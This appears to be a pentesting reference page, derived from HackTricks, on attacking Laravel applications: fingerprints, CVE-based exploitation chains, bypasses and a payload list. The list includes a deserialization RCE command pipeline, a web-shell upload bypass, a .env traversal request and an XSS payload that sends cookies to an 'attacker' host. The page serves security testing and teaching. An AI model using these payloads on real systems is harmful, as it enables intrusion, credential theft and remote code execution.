# Laravel Stack Attacks

`network-services-pentesting/pentesting-web/laravel.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/laravel.md)

> Laravel fingerprinting and its exploitation chain: APP_KEY-driven encrypted-cookie/decrypt() PHP deserialization RCE, debug-mode/Ignition disclosure and RCE, env-override auth bypass, file-validation bypass, and token/signed-URL guard tricks.

## Fire when you see (fingerprints)
- Cookies XSRF-TOKEN and laravel_session (Base64 of JSON {iv,value,mac,tag})
- X-Powered-By header; Blade/Whoops error pages
- Dev endpoints: /_ignition/health-check, /_debugbar, /telescope, /horizon
- Debug-mode error pages exposing source/config (APP_DEBUG=true)
- composer.lock listing laravel/framework, auth0/laravel-auth0, lomkit/laravel-rest-api
- Encrypted cookie structure leaking via Shodan/Censys (every response sets at least one)


## Detection
- Fingerprint via cookies (XSRF-TOKEN/laravel_session), X-Powered-By, Blade errors
- Probe dev endpoints: for p in _ignition/health-check _debugbar telescope horizon; do curl -sk https://target/$p; done ; nuclei -tags laravel
- APP_KEY exposure: path traversal/file disclosure /../.env; debug error page leaks env values
- CVE-2024-52301 env override: visit https://target/?--env=local and look for env-dependent changes (debug banners/verbose errors)
- CVE-2025-27515 file validation: static grep rg -n 'files\.\*' app/ or FormRequest rules() containing files.*; dynamic hook Validator::validate()
- Token guard: curl -i https://target/api/user -H 'Content-Type: application/json' -d '{"api_token":[0]}' and compare vs wrong string token
- Signed URL body override: replay valid signed link with same-named field in JSON/form body, check if action uses body value
- Ecosystem: composer.lock auth0/auth0-php <8.14.0 + AUTH0_SESSION_STORAGE=cookie; lomkit <2.13.0 -> /_rest/users?filters[0][column]=password accepted


## Exploitation
- APP_KEY known -> craft encrypted PHP serialized object; decrypt($payload) auto-unserialize() -> RCE via magic methods (__wakeup/__destruct)
- Build PHPGGC gadget chain (Laravel/RCE13, RCE9, RCE15), encrypt with laravel_crypto_killer.py (CBC+GCM, regenerates mac/tag), deliver to decrypt() sink (route param/cookie/session)
- CVE-2024-55555 Invoice Ninja /route/{hash}->decrypt; CVE-2024-48987 Snipe-IT XSRF-TOKEN cookie; CVE-2024-55556 Crater laravel_session cookie
- CVE-2018-15133 legacy deserialization RCE (5.5.40, 5.6.x<=5.6.29); metasploit unix/http/laravel_token_unserialize_exec
- CVE-2024-52301 register_argc_argv=On: POST /login?--env=preprod flips app environment per-request -> auth bypass where code trusts app()->environment()
- CVE-2025-27515 wildcard files.* validation bypass: craft multipart part names with placeholder tokens so UploadedFile hydrates without image/mimes/max rules -> store web shell
- CVE-2024-13918/13919 Whoops reflected XSS: inject <script>/<img> in route/request param on uncaught exception (APP_DEBUG=true) pre-auth
- CVE-2021-3129 Ignition debug deserialization -> RCE (Ambionics laravel-exploits)


## Escalation
- decrypt() deserialization -> full RCE on host
- Whoops XSS -> steal XSRF-TOKEN, leak stack traces/secrets, pivot to _ignition/execute-solution in victim sessions
- env override -> surface verbose errors / trigger env-gated auth bypass
- files.* bypass -> web shell / log poisoning / signed job deserialization once blob in web-accessible disk (public/ via storage:link)
- Token guard array coercion -> authenticate as existing user (whereIn numeric coercion matches nonnumeric token)
- Auth0 CookieStore (CVE-2025-47275) tag brute-force -> forge sub/app_metadata.roles -> valid Laravel guard session
- lomkit CVE-2025-48490 rule override -> mass assignment / unvalidated filters
- Signed URL body override -> authorization bypass when controller selects account from body field


## Bypasses
- files.* / images.* validation skipped via crafted attribute names (__asterisk__, files.__dot__0, files[0][alt][0], files[0][uuid])
- --env=<value> argv override works per-request, no persistence (needs register_argc_argv=On)
- Token guard: JSON body {"api_token":[0]} (integer array) preserved -> numeric coercion; query api_token[]=0 (string) NOT equivalent
- Signed URL protects path+query only, body field with same name overrides via $request->input()/all()
- Default/hardcoded APP_KEYs shipped in commercial templates (UltimatePOS, Invoice Ninja, XPanel) -> mass key reuse


## Payloads
```
phpggc Laravel/RCE13 system id -b -f | ./laravel_crypto_killer.py encrypt -k <APP_KEY> -v - | xargs -I% curl "https://victim/route/%"
curl -H "Cookie: XSRF-TOKEN=$(cat xsrf.txt)" https://victim/login
POST /login?--env=preprod (body email=a@b.c&password=whatever)
curl -sk https://target/upload -F 'files[0]=@ok.png;type=image/png' -F 'files[0][__asterisk__payload]=@shell.php;type=text/plain'
curl -sk "https://target/boom/%3Cscript%3Efetch('//attacker/x?c='+document.cookie)%3C/script%3E"
curl -i 'https://target/api/user' -H 'Content-Type: application/json' -d '{"api_token":[0]}'
GET /unsubscribe?email=alice%40example.test&signature=VALID (JSON body {"email":"bob@example.test"})
laravel_crypto_killer.py bruteforce -v <cipher> -kf appkeys.txt
GET /..%2f.env ; /../.env
```


## Tools
- laravel-crypto-killer (encrypt/decrypt/bruteforce, CBC+GCM)
- PHPGGC (Laravel/RCE13/RCE9/RCE15)
- nounours (private Go, ~1.5B AES attempts/s)
- metasploit unix/http/laravel_token_unserialize_exec
- kozmic/laravel-poc-CVE-2018-15133
- ambionics/laravel-exploits (CVE-2021-3129)
- nuclei -tags laravel
- Python decrypt/encrypt cookie helper (AES-CBC + HMAC-SHA256)


## Notes
- decrypt() defaults $unserialize=true -> any party knowing 32-byte APP_KEY gets RCE
- Encrypted cookie = Base64(JSON{iv,value,mac,tag}); tag only for AEAD/GCM
- Synacktiv research: ~3.5-4% of internet APP_KEYs crackable offline from leaked tokens; >1000 servers still CVE-2018-15133
- mac = HMAC_SHA256(iv||value, APP_KEY); laravel_crypto_killer regenerates it automatically
- Token guard tricks are built-in token guard only, NOT Sanctum/Passport; fixed 12.68.0/13.29.0
- CVE-2024-13918/13919 affect Laravel 11.9.0-11.35.1 with APP_DEBUG=true


## Diagrams to review (not in text)
- `../../images/image (1046).png` — Screenshot of a Laravel debug-mode (Whoops) error page for http://127.0.0.1:8000/profiles showing exposed source code/config/stack trace; look for leaked env values, file paths, and framework/package versions that confirm debug mode and feed RCE CVEs
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1046).png


## Related
- pentesting-web/mass-assignment-cwe-915.md
- pentesting-web/deserialization/livewire-hydration-synthesizer-abuse.md
- pentesting-web/deserialization/ (PHP magic methods)
- file-upload primitives (web shells, log poisoning)

